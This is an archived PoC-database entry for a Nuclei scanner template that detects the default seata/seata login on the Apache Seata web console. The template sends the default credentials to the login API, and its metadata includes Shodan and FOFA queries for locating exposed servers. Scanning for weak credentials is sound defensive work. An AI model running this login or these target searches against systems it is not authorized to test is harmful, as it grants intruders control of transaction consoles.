---
title: 'apache-seata-default-login: Apache Seata - Default Login'
cve: ''
severity: 高危
type: ''
vendor: apache
product: seata
published: '2026-11-16'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/apache/apache-seata-default-login.yaml
biupoc_url: https://poc.biu.life/ti/IQbqcZxLaCn-Rbrs4F81M7ysFRnCxycnYJweXPk1CBUBV7D3lInXRBt9mONWZQ4BqlcNQn4g4o4eqDlWZjfQAlyjnFQ
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/apache/apache-seata-default-login.yaml
---

# apache-seata-default-login: Apache Seata - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/IQbqcZxLaCn-Rbrs4F81M7ysFRnCxycnYJweXPk1CBUBV7D3lInXRBt9mONWZQ4BqlcNQn4g4o4eqDlWZjfQAlyjnFQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：seata
- **收录日期**：2026-11-16
- **PoC 状态**：Public

## 描述

Apache Seata Server 1.5.0 through 2.3.x ships a web console with the default credentials seata/seata. An attacker can log in to the console and view or manage global transactions, branch sessions and global locks.

## PoC

```yaml
id: apache-seata-default-login

info:
  name: Apache Seata - Default Login
  author: s4e-io
  severity: high
  description: |
    Apache Seata Server 1.5.0 through 2.3.x ships a web console with the default credentials seata/seata. An attacker can log in to the console and view or manage global transactions, branch sessions and global locks.
  reference:
    - https://github.com/apache/incubator-seata/blob/v2.3.0/server/src/main/resources/application.yml
    - https://github.com/apache/incubator-seata/pull/7261
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
    cpe: cpe:2.3:a:apache:seata:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    vendor: apache
    product: seata
    shodan-query: http.title:"Seata"
    fofa-query: title="Seata"
  tags: seata,apache,default-login,vuln

flow: http(1) && http(2)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    host-redirects: true
    max-redirects: 2

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(body, "<title>Seata</title>")'
        condition: and
        internal: true

  - raw:
      - |
        POST /api/v1/auth/login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {"username":"{{username}}","password":"{{password}}"}

    attack: pitchfork
    payloads:
      username:
        - seata
      password:
        - seata

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(content_type, "application/json")'
          - 'contains_all(body, "\"data\":\"Bearer","\"success\":true")'
          - 'regex("(?mi)^authorization:\\s*Bearer\\s+ey", header)'
        condition: and

    extractors:
      - type: dsl
        dsl:
          - username + ":" + password
# digest: 490a00463044022053644005c2dbb12b59388a524b0e4bfa7023f58b629000a8f7300784be034873022019291a92590c070717a60047af79bfbf1d5d8e2cd3f074e59b85a0d37462409e:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_apache-seata-default-login-apache-seata-default-login.yaml`](../../pocs/2026/2026_apache-seata-default-login-apache-seata-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/apache/apache-seata-default-login.yaml
